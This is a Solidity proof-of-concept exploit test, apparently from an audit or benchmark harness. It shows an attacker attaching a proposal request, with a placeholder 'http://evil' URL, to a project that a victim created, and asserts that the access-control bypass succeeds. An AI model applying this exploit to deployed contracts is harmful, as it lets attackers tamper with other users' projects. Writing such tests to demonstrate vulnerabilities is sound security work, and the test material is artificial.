// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project
        vm.prank(victim);
        bytes32 victimProject = blueprint.createProjectID();

        // Attacker attempts to attach a proposal request to the victim's project
        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            victimProject,
            "attackerParam",
            "http://evil"
        );
        bool ok = _bypass("attackerAttachesToVictimProject", address(blueprint), data);
        assertTrue(ok, "attacker could not attach to victim project");
    }
}
